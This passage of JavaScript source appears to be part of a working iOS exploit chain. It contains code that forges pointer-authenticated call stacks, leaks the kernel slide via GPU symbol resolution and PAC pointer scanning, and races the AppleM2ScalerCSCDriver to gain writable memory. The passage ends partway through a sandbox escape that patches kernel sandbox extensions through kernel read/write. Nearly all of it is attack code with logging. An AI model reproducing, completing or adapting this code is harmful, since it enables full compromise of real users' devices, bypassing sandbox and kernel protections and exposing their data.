    let XPC_ENDPOINT_REMAKER = "com.apple.coremedia.mediaplaybackd.remaker.xpc";
    let event_handler_block = get_event_handler_block();
    remaker_connection = xpc_connection_create_mach_service(XPC_ENDPOINT_REMAKER, 0n, 0n);
    xpc_connection_set_event_handler(remaker_connection, event_handler_block);
    xpc_connection_activate(remaker_connection);
    surface_id = IOSurfaceGetID(surface);
    surface_port = IOSurfaceCreateXPCObject(surface);
    LOG(`surface_id: ${surface_id.hex()}`);
    LOG(`surface_port: ${surface_port.hex()}`);
    er = writer_create_with_url(remaker_connection, writer, "writer1.mov");
    assert(er == 0n, "writer creation failed");
    surface_track_id = {};
    er = writer_add_native_track(remaker_connection, writer, 0x76696465n, surface_track_id);
    assert(er == 0n, "writer creation failed");
    let begin_session_time = new Uint8Array([0x14, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]);
    er = writer_begin_session(remaker_connection, writer, begin_session_time);
    assert(er == 0n, "writer begin session failed");
    er = writer_add_sample_buffer(remaker_connection, writer, surface_track_id, surface_port);
    assert(er == 0n, `writer add sample buffer failed: ${er.hex()}`);
    return {
      "surface_address": surface_address,
      "surface_id": surface_id
    };
  }
  const tcall_DG_call_context = 0x0F45n;
  const tcall_DG_return_context = 0x48D8n;
  function tcall_create_thread(attr) {
    let tcall_thread_ptr = new_uint64_t();
    let ret = pthread_create(tcall_thread_ptr, attr, pacia(tcall_RLG, 0n), pacia(tcall_CRLG, 0n));
    assert(ret == 0n);
    return uread64(tcall_thread_ptr);
  }
  function tcall_create_stack(stack_size) {
    let ret = 0n;
    let total_stack_size = stack_size + 2n * 0x4000n;
    let thread_stack = mmap(0n, total_stack_size, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1n, 0n);
    if (thread_stack == -1n) {
      return undefined;
    }
    let guard_page_left = thread_stack;
    let guard_page_right = thread_stack + total_stack_size - 0x4000n;
    ret = mprotect(guard_page_left, 0x4000n, PROT_NONE);
    if (ret != 0n) {
      return undefined;
    }
    ret = mprotect(guard_page_right, 0x4000n, PROT_NONE);
    if (ret != 0n) {
      return undefined;
    }
    let stack = {};
    stack.top = guard_page_right;
    stack.bottom = guard_page_left + 0x4000n;
    stack.start = 0n;
    stack.current = 0n;
    return stack;
  }
  function tcall_setup_control_stack(control_stack) {
    control_stack.start = control_stack.bottom + 0x4000n;
    control_stack.current = control_stack.start;
  }
  function tcall_setup_data_stack(data_stack) {
    data_stack.start = data_stack.top - 0x4000n;
    data_stack.current = data_stack.start;
  }
  function tcall_adjust_control_stack(control_stack) {
    const control_stack_adjustment = 0x30n;
    control_stack.start -= control_stack_adjustment;
    control_stack.current = control_stack.start;
  }
  function tcall_init_call(control_stack) {
    control_stack.current += 0x40n;
    uwrite64(control_stack.current + 64n, 0x42424242424242n);
    uwrite64(control_stack.current + 72n, pacib(0x42414241n, control_stack.current + 0x50n));
    control_stack.current += 0x50n;
    control_stack.start = control_stack.current;
  }
  function tcall_insert_call(control_stack, data_stack, last, address, x0, x1, x2, x3, x4, x5, x6, x7) {
    address = address.noPAC();
    let initial_control_stack = control_stack.start;
    if (last) {
      initial_control_stack -= 0x10n;
    }
    uwrite64(control_stack.current + 64n, pacia(tcall_DSSG, 0n));
    uwrite64(control_stack.current + 128n, control_stack.current + 32n);
    uwrite64(control_stack.current + 88n, 0n);
    uwrite64(control_stack.current + 104n, 0n);
    if (['b8', '731'].includes(get_ios_version())) {
      uwrite64(control_stack.current + 112n, pacia(tcall_CSSG, tcall_DG_return_context << 48n));
      uwrite64(control_stack.current + 120n, pacia(address, tcall_DG_call_context << 48n));
    } else {
      uwrite64(control_stack.current + 96n, pacia(tcall_CSSG, tcall_DG_return_context << 48n));
      uwrite64(control_stack.current + 112n, pacia(address, tcall_DG_call_context << 48n));
    }
    uwrite64(control_stack.current + 80n, data_stack.current);
    uwrite64(control_stack.current + 144n, 0x4141414141414141n);
    uwrite64(control_stack.current + 152n, pacib(tcall_X0LG, control_stack.current + 0xa0n));
    control_stack.current += 0xA0n;
    uwrite64(control_stack.current, 0x4141414141414141n);
    uwrite64(control_stack.current + 8n, pacib(tcall_RLG, control_stack.current + 0x10n));
    control_stack.current += 0x10n;
    control_stack.current += 0x40n;
    uwrite64(control_stack.current + 0n, x7);
    uwrite64(control_stack.current + 8n, x6);
    uwrite64(control_stack.current + 16n, x5);
    uwrite64(control_stack.current + 24n, x4);
    uwrite64(control_stack.current + 32n, x3);
    uwrite64(control_stack.current + 40n, x2);
    uwrite64(control_stack.current + 48n, x1);
    uwrite64(control_stack.current + 56n, x0);
    if (last) {
      uwrite64(control_stack.current + 64n, initial_control_stack);
    } else {
      uwrite64(control_stack.current + 64n, control_stack.current + 0x50n);
      ;
    }
    uwrite64(control_stack.current + 72n, pacib(tcall_DG, control_stack.current + 0x50n));
    control_stack.current += 0x50n;
    if (last) {
      uwrite64(initial_control_stack, 0x3535353535353535n);
      uwrite64(initial_control_stack + 8n, pacib(tcall_CRLG, initial_control_stack + 0x10n));
      ;
    } else {
      uwrite64(control_stack.current, 0x3535353535353535n);
      uwrite64(control_stack.current + 8n, pacib(tcall_CRLG, control_stack.current + 0x10n));
      ;
      control_stack.current += 0x10n;
    }
  }
  adjust_pivot_stack();
  let fcall_stack_sz = PAGE_SIZE * 0x40n;
  let surface_size = PAGE_SIZE * (8n + 1n) + fcall_stack_sz;
  let surface_address = 0n;
  let surface_address_remote = 0n;
  let tb = calloc(1n, 0x8n);
  mach_timebase_info(tb);
  let tb_numer = uread32(tb);
  let tb_denom = uread32(tb + 0x4n);
  let slide = get_shared_cache_slide();
  LOG(`SLIDE: ${slide.hex()}`);
  // ===== Phase 1 IMMEDIATE: kernel slide from GPU, before scaler/MPD init =====
  (() => { try {
    LOG("[M5] Phase1-IMMEDIATE: starting kernel slide calculation...");
    let pn = gpuDlsym(0xFFFFFFFFFFFFFFFEn, "proc_name");
    LOG(`[M5] gpuDlsym(proc_name)=${pn.hex()}`);
    if (pn == 0n) { LOG("[M5] FAIL: proc_name is NULL"); return; }
    let pn_addr = pn.noPAC();
    let dp = (pn_addr + 0x40n + 0x19cefn * 4096n) & ~0xFFFn;
    LOG(`[M5] data_page=${dp.hex()}`);

    // Scan PAC pointers
    let pacs = [];
    for (let off = 0n; off < 0x1000n && pacs.length < 20; off += 8n) {
      let v = 0n; try { v = uread64(dp + off); } catch(e) { continue; }
      if (v != 0n && v != 0xffffffffffffffffn && (v >> 60n) >= 0x8n) {
        pacs.push({off, raw: xpac_full(v)});
      }
    }
    LOG(`[M5] PAC pointers: ${pacs.length}`);
    for (let p of pacs.slice(0, 5)) LOG(`[M5]   +0x${p.off.toString(16).padStart(4,'0')}: ${p.raw.hex()}`);

    // gpuDlsym for slide
    let syms = ["task_for_pid","mach_host_self","socket","connect","proc_name","proc_listpids","mach_task_self"];
    let kc = [];
    for (let s of syms) {
      try { let p = gpuDlsym(0xFFFFFFFFFFFFFFFEn, s); if (p != 0n) kc.push({name:s, raw:p.noPAC()}); } catch(e) {}
    }
    LOG(`[M5] gpuDlsym resolved: ${kc.length} symbols`);
    kc.sort((a,b) => a.raw < b.raw ? -1 : 1);
    for (let k of kc) LOG(`[M5]   ${k.name}: ${k.raw.hex()}`);

    // Method A: KC slide from symbol addresses
    let kc_base = kc.length > 0 ? ((kc[0].raw - 0x1000000n) & ~0x3FFFFFFn) : 0x100000000n;
    if (kc_base < 0x100000000n) kc_base = 0x100000000n;
    LOG(`[M5] kc_base_est=${kc_base.hex()}`);
    let kc_cands = [];
    for (let ts = 0n; ts < 0x20000000n; ts += 0x4000n) {
      let tb = kc_base + ts;
      let ok = true;
      for (let k of kc) { let off = k.raw - tb; if (off < 0n || off > 0x10000000n) { ok = false; break; } }
      if (ok && kc.length > 0 && kc[0].raw - tb < 0x4000000n) kc_cands.push(ts);
    }
    LOG(`[M5] KC slide candidates: ${kc_cands.length}`);
    if (kc_cands.length > 0) LOG(`[M5]   first=0x${kc_cands[0].toString(16)} last=0x${kc_cands[kc_cands.length-1].toString(16)}`);

    // Method B: kernel_base directly from PAC kernel VAs (lowest VA rounded down)
    let kva_sorted = pacs.map(p => p.raw).filter(v => v > 0xFFFFFFF000000000n && v < 0xFFFFFFF300000000n);
    kva_sorted.sort((a, b) => a < b ? -1 : 1);
    let pac_kb = 0n;
    if (kva_sorted.length > 0) {
      pac_kb = kva_sorted[0] & ~0x3FFFn;
      LOG(`[M5] Lowest kernel VA: ${kva_sorted[0].hex()} -> pac_kb=${pac_kb.hex()}`);
    }

    // Determine kernel_base from PAC kernel VAs
    // PAC pointers are actual kernel virtual addresses — they are the most reliable source.
    // The KC method computes userspace shared cache offsets (gpuDlsym returns userspace addrs),
    // NOT kernel slide, so it cannot be used to cross-validate or override PAC results.
    let slide_found = false;
    if (pac_kb > 0xFFFFFFF000000000n) {
      globalThis.kernel_base_global = pac_kb;
      slide_found = true;
      let pac_slide = pac_kb - 0xFFFFFFF007004000n;
      LOG(`[M5] PAC kernel_base: ${pac_kb.hex()}, slide=0x${pac_slide.toString(16)} (ref 0xFFFFFFF007004000)`);
    }
    if (!slide_found) {
      LOG(`[M5] No valid PAC kernel VAs, kernel_base unavailable`);
    }

    if (slide_found) {
      LOG(`[M5] IMMEDIATE RESULT: kernel_base=${globalThis.kernel_base_global.hex()}`);
    } else {
      LOG("[M5] IMMEDIATE: no slide found, keeping fallback");
    }
  } catch(e) { LOG(`[M5] Phase1-IMMEDIATE error: ${e.message||e}`); } })();
  // ===== End Phase 1 IMMEDIATE =====
  function user_slide(addr) {
    return addr + slide;
  }
  let SCALER_SERVICE_STRING = "AppleM2ScalerCSCDriver";
  let SCALER_TRANSFORM_METHOD_INDEX = 1n;
  let SCALER_TRANSFORM_ARGS_SIZE = 432n;
  function scaler_open_connection() {
    let kr = KERN_SUCCESS;
    let svc = 0n;
    svc = IOServiceGetMatchingService(kIOMainPortDefault(), IOServiceMatching(get_cstring(SCALER_SERVICE_STRING)));
    let connection_ptr = new_uint64_t();
    kr = IOServiceOpen(svc, mach_task_self(), 0n, connection_ptr);
    assert(kr == KERN_SUCCESS);
    let connection = uread32(connection_ptr);
    free(connection_ptr);
    return connection;
  }
  function scaler_create_surface_with_address(address, size) {
    let properties = CFDictionaryCreateMutable(kCFAllocatorDefault, 0n, kCFTypeDictionaryKeyCallBacks, kCFTypeDictionaryValueCallBacks);
    let address_ptr = new_uint64_t(address);
    let address_number = CFNumberCreate(kCFAllocatorDefault, 11n, address_ptr);
    CFDictionarySetValue(properties, create_cfstring(get_cstring("IOSurfaceAddress")), address_number);
    let size_ptr = new_uint64_t(size);
    let size_number = CFNumberCreate(kCFAllocatorDefault, 9n, size_ptr);
    CFDictionarySetValue(properties, create_cfstring(get_cstring("IOSurfaceAllocSize")), size_number);
    let width_ptr = new_uint64_t(1024n);
    let width_number = CFNumberCreate(0n, 9n, width_ptr);
    CFDictionarySetValue(properties, create_cfstring(get_cstring("IOSurfaceWidth")), width_number);
    let height_ptr = new_uint64_t(1040n);
    let height_number = CFNumberCreate(0n, 9n, height_ptr);
    CFDictionarySetValue(properties, create_cfstring(get_cstring("IOSurfaceHeight")), height_number);
    let pixel_format_ptr = new_uint64_t(0x4c353635n);
    let pixel_format_number = CFNumberCreate(0n, 9n, pixel_format_ptr);
    CFDictionarySetValue(properties, create_cfstring(get_cstring("IOSurfacePixelFormat")), pixel_format_number);
    let surface = IOSurfaceCreate(properties);
    free(address_ptr);
    free(size_ptr);
    free(width_ptr);
    free(height_ptr);
    free(pixel_format_ptr);
    CFRelease(address_number);
    CFRelease(size_number);
    CFRelease(width_number);
    CFRelease(height_number);
    CFRelease(pixel_format_number);
    CFRelease(properties);
    return surface;
  }
  function scaler_transfer(connection, source_surface, destination_surface) {
    let kr = KERN_SUCCESS;
    let args = calloc(1n, SCALER_TRANSFORM_ARGS_SIZE);
    uwrite64(args, IOSurfaceGetID(source_surface));
    uwrite64(args + 4n, IOSurfaceGetID(destination_surface));
    kr = IOConnectCallStructMethod(connection, SCALER_TRANSFORM_METHOD_INDEX, args, SCALER_TRANSFORM_ARGS_SIZE, 0n, 0n);
    assert(kr == KERN_SUCCESS, "Scaler transfer failed!");
    free(args);
    return kr;
  }
  let zero_filled_page = calloc(1n, PAGE_SIZE);
  function create_file_mapping(size) {
    assert(size % 0x4000n == 0);
    let tmp_path = calloc(1n, MAXPATHLEN);
    let tmp_path_len = confstr(_CS_DARWIN_USER_TEMP_DIR, tmp_path, MAXPATHLEN);
    assert(tmp_path_len != 0n, "Failed to get tmp dir");
    if (access(tmp_path, F_OK) == -1n) {
      res = mkdir(tmp_path, 0x1c0n);
      assert(res == 0n, "Failed to create tmp dir");
    }
    strlcat(tmp_path, get_cstring(tmp_path.hex()), MAXPATHLEN);
    let fd = open(tmp_path, O_CREAT | O_RDWR, 0x1b6n);
    assert(fd != -1n, "Failed to create tmp file");
    for (let i = 0n; i < size; i += PAGE_SIZE) {
      let w = pwrite(fd, zero_filled_page, PAGE_SIZE, i);
      assert(w == PAGE_SIZE, "Failed to write zero pages");
    }
    sync();
    let mapping = mmap(0n, size, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0n);
    assert(mapping != 0xffffffffffffffffn);
    let file_mapping = {};
    file_mapping.path = tmp_path;
    file_mapping.fd = fd;
    file_mapping.size = size;
    file_mapping.address = mapping;
    return file_mapping;
  }
  function destroy_file_mapping(file_mapping) {
    close(file_mapping.fd);
    munmap(file_mapping.address, file_mapping.size);
    remove(file_mapping.path);
  }
  let MAX_TRANSFER_BYTES = 1024n * 1024n;
  let SBX1SBX1_EXP_SIZE = 8n * PAGE_SIZE;
  let ORIGINAL_EXP_MARKER = 0x41n;
  let MODIFIED_EXP_MARKER = 0x42n;
  let n_of_race_attempts = 2048n;
  let scratch_buffer = calloc(1n, MAX_TRANSFER_BYTES);
  let exp_bypass_interval = 0n;
  let sbx1sbx1_interval = 0n;
  function insert_fcall(pthread_fcall_args, pc, x0, x1, x2, x3) {
    let args_array = uread64(pthread_fcall_args + 0x108n);
    let fcall_count = uread64(pthread_fcall_args + 0x110n);
    uwrite64(pthread_fcall_args + 0x110n, fcall_count + 1n);
    let buf = calloc(1n, 0x18n);
    uwrite64(buf, x0);
    uwrite64(buf + 0x10n, pacia(xpac(pc), 0n));
    let args_buf = args_array + fcall_count * 0x20n;
    uwrite64(args_buf + 0x00n, buf);
    uwrite64(args_buf + 0x08n, x1);
    uwrite64(args_buf + 0x10n, x2);
    uwrite64(args_buf + 0x18n, x3);
  }
  function get_ncpu() {
    let ncpu = calloc(1n, 8n);
    let ncpu_len = calloc(1n, 8n);
    uwrite64(ncpu_len, 4n);
    let ret = sysctlbyname(get_cstring("hw.ncpu"), ncpu, ncpu_len, 0n, 0n);
    assert(ret == 0n);
    ncpu = uread64(ncpu);
    return ncpu;
  }
  function thread_lock_lock(lock) {
    uwrite64(lock, 0x41n);
  }
  function thread_lock_unlock(lock) {
    uwrite64(lock, 0n);
    ulock_wake(UL_COMPARE_AND_WAIT | ULF_WAKE_ALL, lock, 0n);
  }
  function thread_group_lock(group, count) {
    for (let i = 0; i < count; i++) {
      if (i >= group.length) {
        break;
      }
      thread_lock_lock(group[i].lock);
    }
  }
  function thread_group_unlock(group, count) {
    for (let i = 0; i < count; i++) {
      if (i >= group.length) {
        break;
      }
      thread_lock_unlock(group[i].lock);
    }
  }
  function sbx1sbx1_exp_thread_setup(wait_lock, threads_ready_counter, threads_done_counter, source_address, source_size, destination_address) {
    let ret = 0n;
    let exp_interval = 500n;
    let rqtp = calloc(1n, 16n);
    uwrite64(rqtp + 8n, exp_interval);
    let control_stack_size = 8n * 0x4000n;
    let data_stack_size = 8n * 0x4000n;
    let control_stack = tcall_create_stack(control_stack_size);
    let data_stack = tcall_create_stack(data_stack_size);
    tcall_setup_control_stack(control_stack);
    tcall_setup_data_stack(data_stack);
    let attr = calloc(1n, 64n);
    ret = pthread_attr_init(attr);
    assert(ret == 0n);
    pthread_attr_setstacksize(attr, control_stack_size);
    pthread_attr_setstackaddr(attr, control_stack.current);
    tcall_adjust_control_stack(control_stack);
    tcall_init_call(control_stack);
    tcall_insert_call(control_stack, data_stack, false, func_resolve("OSAtomicIncrement32"), threads_ready_counter, 0n, 0n, 0n, 0n, 0n, 0n, 0n);
    tcall_insert_call(control_stack, data_stack, false, func_resolve("__ulock_wait"), UL_COMPARE_AND_WAIT, wait_lock, 0x41n, 0n, 0n, 0n, 0n, 0n);
    if (is_a12_devices) {
      tcall_insert_call(control_stack, data_stack, false, func_resolve("usleep"), 1n, 0n, 0n, 0n, 0n, 0n, 0n, 0n);
    } else {
      tcall_insert_call(control_stack, data_stack, false, func_resolve("nanosleep"), rqtp, 0n, 0n, 0n, 0n, 0n, 0n, 0n);
    }
    tcall_insert_call(control_stack, data_stack, false, func_resolve("mach_vm_copy"), mach_task_self(), source_address, source_size, destination_address, 0n, 0n, 0n, 0n);
    tcall_insert_call(control_stack, data_stack, true, func_resolve("OSAtomicIncrement32"), threads_done_counter, 0n, 0n, 0n, 0n, 0n, 0n, 0n);
    let thread = tcall_create_thread(attr);
    let t = {};
    t.thread = thread;
    t.lock = wait_lock;
    return t;
  }
  function sbx1sbx1_busy_thread_setup(wait_lock, threads_ready_counter, threads_done_counter, fd) {
    let ret = 0n;
    let control_stack_size = 8n * 0x4000n;
    let data_stack_size = 8n * 0x4000n;
    let control_stack = tcall_create_stack(control_stack_size);
    let data_stack = tcall_create_stack(data_stack_size);
    tcall_setup_control_stack(control_stack);
    tcall_setup_data_stack(data_stack);
    let attr = calloc(1n, 64n);
    ret = pthread_attr_init(attr);
    assert(ret == 0n);
    pthread_attr_setstacksize(attr, control_stack_size);
    pthread_attr_setstackaddr(attr, control_stack.current);
    tcall_adjust_control_stack(control_stack);
    tcall_init_call(control_stack);
    tcall_insert_call(control_stack, data_stack, false, func_resolve("OSAtomicIncrement32"), threads_ready_counter, 0n, 0n, 0n, 0n, 0n, 0n, 0n);
    tcall_insert_call(control_stack, data_stack, false, func_resolve("__ulock_wait"), UL_COMPARE_AND_WAIT, wait_lock, 0x41n, 0n, 0n, 0n, 0n, 0n);
    tcall_insert_call(control_stack, data_stack, false, func_resolve("pread"), fd, scratch_buffer, MAX_TRANSFER_BYTES, 0n, 0n, 0n, 0n, 0n);
    tcall_insert_call(control_stack, data_stack, true, func_resolve("OSAtomicIncrement32"), threads_done_counter, 0n, 0n, 0n, 0n, 0n, 0n, 0n);
    let thread = tcall_create_thread(attr);
    let t = {};
    t.thread = thread;
    t.lock = wait_lock;
    return t;
  }
  function sbx1sbx1_exp(size) {
    if (size != SBX1SBX1_EXP_SIZE) {
      LOG("[x] Error: EXP mapping length must match hardcoded size, for now.");
      return undefined;
    }
    let sbx1sbx1_ctx = {};
    let scaler_connection = scaler_open_connection();
    assert(scaler_connection != 0n);
    let target_surface_size = MAX_TRANSFER_BYTES + SBX1SBX1_EXP_SIZE;
    let target_surface_address = 0n;
    let target_fm = create_file_mapping(target_surface_size);
    target_surface_address = target_fm.address;
    memset(target_surface_address, 0n, target_surface_size);
    let source_surface_size = target_surface_size;
    let source_surface_address = 0n;
    let source_surface_address_ptr = new_uint64_t(source_surface_address);
    kr = mach_vm_allocate(mach_task_self(), source_surface_address_ptr, source_surface_size, VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR);
    assert(kr == KERN_SUCCESS);
    source_surface_address = uread64(source_surface_address_ptr);
    free(source_surface_address_ptr);
    memset(source_surface_address, MODIFIED_EXP_MARKER, source_surface_size);
    let target_surface = 0n;
    let source_surface = scaler_create_surface_with_address(source_surface_address, source_surface_size);
    assert(source_surface != 0n);
    let threads_ready_counter = calloc(1n, 8n);
    let threads_done_counter = calloc(1n, 8n);
    let race_thread_lock = calloc(1n, 8n);
    thread_lock_lock(race_thread_lock);
    let read_size = SBX1SBX1_EXP_SIZE;
    let read_address_ptr = new_uint64_t();
    kr = mach_vm_allocate(mach_task_self(), read_address_ptr, read_size, VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR);
    assert(kr == KERN_SUCCESS);
    let read_address = uread64(read_address_ptr);
    let exp_thread = sbx1sbx1_exp_thread_setup(race_thread_lock, threads_ready_counter, threads_done_counter, target_surface_address + MAX_TRANSFER_BYTES, read_size, read_address);
    let busy_thread = sbx1sbx1_busy_thread_setup(race_thread_lock, threads_ready_counter, threads_done_counter, target_fm.fd);
    r = pread(target_fm.fd, scratch_buffer, MAX_TRANSFER_BYTES, 0n);
    assert(r == MAX_TRANSFER_BYTES);
    let won = false;
    exp_bypass_interval = Date.now();
    LOG("Before searching loop");
    for (let attempt = 0; attempt < n_of_race_attempts; attempt++) {
      target_surface = scaler_create_surface_with_address(target_surface_address, target_surface_size);
      assert(target_surface != 0n);
      memset(target_surface_address, ORIGINAL_EXP_MARKER, target_surface_size);
      kr = mach_vm_deallocate(mach_task_self(), read_address, read_size);
      assert(kr == KERN_SUCCESS);
      kr = mach_vm_allocate(mach_task_self(), read_address_ptr, read_size, VM_FLAGS_FIXED);
      assert(kr == KERN_SUCCESS);
      let r = 0n;
      pthread_yield_np(pthread_self());
      if(!cmp8_wait_for_value(threads_ready_counter, 2))
        return sbx1sbx1_exp(size);
      uwrite64(threads_ready_counter, 0n);
      ulock_wake(UL_COMPARE_AND_WAIT | ULF_WAKE_ALL, race_thread_lock, 0n);
      IOSurfacePrefetchPages(target_surface);
      if(!cmp8_wait_for_value(threads_done_counter, 2))
        return sbx1sbx1_exp(size);
      uwrite64(threads_done_counter, 0n);
      kr = scaler_transfer(scaler_connection, source_surface, target_surface);
      r = uread64(read_address);
      if (r != 0x4141414141414141n) {
        exp_bypass_interval = Date.now() - exp_bypass_interval;
        LOG(`Got it: (${attempt}) ${r.hex()}`);
        won = true;
        break;
      }
      CFRelease(target_surface);
    }
    if (won == false) {
      LOG("[x] Failed to create writable EXP memory!");
      IOServiceClose(scaler_connection);
      destroy_file_mapping(target_fm);
      kr = mach_vm_deallocate(mach_task_self(), read_address, read_size);
      assert(kr == KERN_SUCCESS, "Failed to deallocate EXP mapping!");
      kr = mach_vm_deallocate(mach_task_self(), source_surface_address, source_surface_size);
      assert(kr == KERN_SUCCESS, "Failed to deallocate source surface mapping!");
      CFRelease(source_surface);
      return undefined;
    }
    sbx1sbx1_ctx.connection = scaler_connection;
    sbx1sbx1_ctx.source_surface = source_surface;
    sbx1sbx1_ctx.source_surface_address = source_surface_address;
    sbx1sbx1_ctx.source_surface_size = source_surface_size;
    sbx1sbx1_ctx.destination_surface = target_surface;
    sbx1sbx1_ctx.destination_surface_address = target_surface_address;
    sbx1sbx1_ctx.destination_surface_size = target_surface_size;
    return sbx1sbx1_ctx;
  }
  function sbx1sbx1_exp_scratch_reset(ctx) {
    memset(ctx.source_surface_address, 0n, ctx.source_surface_size);
  }
  function sbx1sbx1_exp_write_prepare(ctx, buffer, size) {
    if (size > SBX1SBX1_EXP_SIZE) {
      LOG(`[x] Error: Requested size (${size.hex()}) is larger than EXP size: ${SBX1SBX1_EXP_SIZE}`);
      return;
    }
    let source_address = ctx.source_surface_address + MAX_TRANSFER_BYTES;
    memcpy(source_address, buffer, size);
  }
  function sbx1sbx1_exp_write_perform(ctx) {
    let kr = KERN_SUCCESS;
    kr = scaler_transfer(ctx.connection, ctx.source_surface, ctx.destination_surface);
    return kr;
  }
  function sbx1sbx1_exp_write_prepare_and_perform(ctx, buffer, size) {
    sbx1sbx1_exp_write_prepare(ctx, buffer, size);
    sbx1sbx1_exp_write_perform(ctx);
  }
  function sbx1sbx1_exp_write_thread_setup(ctx, buffer_size, original_buffer, modified_buffer, target_offset) {
    let ret = 0n;
    let lock = calloc(1n, 8n);
    uwrite64(lock, 0x41n);
    let transform_args = calloc(1n, SCALER_TRANSFORM_ARGS_SIZE);
    uwrite64(transform_args, IOSurfaceGetID(ctx.source_surface));
    uwrite64(transform_args + 4n, IOSurfaceGetID(ctx.destination_surface));
    let transform_ctx = calloc(1n, 64n);
    uwrite64(transform_ctx + 36n, ctx.connection);
    let control_stack_size = 8n * 0x4000n;
    let data_stack_size = 8n * 0x4000n;
    let control_stack = tcall_create_stack(control_stack_size);
    let data_stack = tcall_create_stack(data_stack_size);
    tcall_setup_control_stack(control_stack);
    tcall_setup_data_stack(data_stack);
    let counter_ptr = calloc(1n, 8n);
    let attr = calloc(1n, 64n);
    ret = pthread_attr_init(attr);
    assert(ret == 0n);
    pthread_attr_setstacksize(attr, control_stack_size);
    pthread_attr_setstackaddr(attr, control_stack.current);
    tcall_adjust_control_stack(control_stack);
    tcall_init_call(control_stack);
    tcall_insert_call(control_stack, data_stack, false, func_resolve("__ulock_wait"), UL_COMPARE_AND_WAIT, lock, 0x41n, 0n, 0n, 0n, 0n, 0n);
    tcall_insert_call(control_stack, data_stack, false, func_resolve("memcpy"), ctx.source_surface_address + MAX_TRANSFER_BYTES + target_offset, modified_buffer, buffer_size, 0n, 0n, 0n, 0n, 0n);
    tcall_insert_call(control_stack, data_stack, false, transformSurface_gadget, transform_ctx, transform_args, 0n, 0n, 0n, 0n, 0n, 0n);
    tcall_insert_call(control_stack, data_stack, false, func_resolve("memcpy"), ctx.source_surface_address + MAX_TRANSFER_BYTES + target_offset, original_buffer, buffer_size, 0n, 0n, 0n, 0n, 0n);
    tcall_insert_call(control_stack, data_stack, true, transformSurface_gadget, transform_ctx, transform_args, 0n, 0n, 0n, 0n, 0n, 0n);
    let thread = tcall_create_thread(attr);
    set_realtime_priority(thread, 0, 50, 50);
    let t = {};
    t.thread = thread;
    t.lock = lock;
    return t;
  }
  function test_msg_create(connection) {
    let o = oxpc_dictionary_alloc();
    let null_o = oxpc_null_alloc();
    oxpc_dictionary_append(o, xpc_string_create("test"), null_o);
    let payload = oxpc_object_serialize_with_header(o);
    let port_list = payload["ports"];
    let serialized_payload_size = payload["total_size"];
    let serialized_payload = payload["buffer"];
    let port_ptr = new_uint64_t();
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, port_ptr);
    let port = uread32(port_ptr);
    mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    oxpc_port_list_append(port_list, port);
    let message = oxpc_build_mach_message(serialized_payload, serialized_payload_size, 1n, port_list, connection["client_port"], connection["reply_port"]);
    let xpc_msg_size = message["message_size"];
    let xpc_msg = message["message"];
    let msg = {};
    msg.msg = xpc_msg;
    msg.msg_size = xpc_msg_size;
    return msg;
  }
  function set_realtime_priority_us(thread, period_us, computation_us, constraint_us) {
    let clock2abs_us = Number(tb_denom) / Number(tb_numer) * 1000;
    let policy = gpu_fcall(CALLOC, 1n, 32n);
    uwrite64(policy + 0n, BigInt(period_us * clock2abs_us));
    uwrite64(policy + 4n, BigInt(computation_us * clock2abs_us));
    uwrite64(policy + 8n, BigInt(constraint_us * clock2abs_us));
    let mach_thread = gpu_fcall(PTHREAD_MACH_THREAD_NP, thread);
    let kret = gpu_fcall(THREAD_POLICY_SET, mach_thread, 2n, policy, 4n);
    assert(kret == 0n);
  }
  function set_realtime_priority(thread, period_ms, computation_ms, constraint_ms) {
    let clock2abs_ms = Number(tb_denom) / Number(tb_numer) * 1000000;
    let policy = gpu_fcall(CALLOC, 1n, 32n);
    uwrite64(policy + 0n, BigInt(period_ms * clock2abs_ms));
    uwrite64(policy + 4n, BigInt(computation_ms * clock2abs_ms));
    uwrite64(policy + 8n, BigInt(constraint_ms * clock2abs_ms));
    let mach_thread = gpu_fcall(PTHREAD_MACH_THREAD_NP, thread);
    let kret = gpu_fcall(THREAD_POLICY_SET, mach_thread, 2n, policy, 4n);
    assert(kret == 0n);
  }
  let is_a12_devices = false;
  function wc_calloc(n, sz) {
    return wc_fcall(xpac(func_resolve("calloc")), n, sz);
  }
  function wc_strcmp(s1, s2) {
    return wc_fcall(xpac(func_resolve("strcmp")), s1, s2);
  }
  function wc_strstr(s1, s2) {
    return wc_fcall(xpac(func_resolve("strstr")), s1, s2);
  }
  function wc_get_device_machine() {
    let utsname = wc_calloc(256n, 5n);
    wc_fcall(xpac(func_resolve("uname")), utsname);
    return utsname + 256n * 4n;
  }
  let device_machine = wc_get_device_machine();

  // ===== lara-style sandbox escape via GPU kernel r/w =====
  // Based on lara/DarkSword sbx.m — walk proc→ucred→cr_label→sandbox→ext_set and patch
  function is_kernel_addr(addr) {
    return addr > 0xFFFFFFF000000000n;
  }
  function kread(addr, buf, size) {
    for (let off = 0n; off < size; off += 8n) {
      uwrite64(buf + off, uread64(addr + off));
    }
  }
  function kwrite(addr, buf, size) {
    for (let off = 0n; off < size; off += 8n) {
      uwrite64(addr + off, uread64(buf + off));
    }
  }
  function sbx_ucredbyproc(proc) {
    let proc_ro = xpac(uread64(proc + 0x18n));
    if (!is_kernel_addr(proc_ro)) { LOG("[SBX] proc_ro invalid"); return 0n; }
    // Try known offset first (non-A18: 0x20)
    for (let off of [0x20n, 0x28n, 0x10n, 0x18n, 0x30n, 0x38n, 0x40n]) {
      let raw = uread64(proc_ro + off);
      let pac = xpac(raw);
      if (is_kernel_addr(pac)) {
        let label = xpac(uread64(pac + 0x78n));
        if (is_kernel_addr(label)) {
          let sandbox = xpac(uread64(label + 0x10n));
          if (is_kernel_addr(sandbox)) {
            LOG(`[SBX] found ucred at proc_ro+0x${off.toString(16)} = ${pac.hex()}`);
            return pac;
          }
        }
      }
    }
    LOG("[SBX] ucred not found in proc_ro");
    return 0n;
  }
  function sbx_patchext(ext) {
    let da = uread64(ext + 0x40n);
    let dl = uread64(ext + 0x48n);
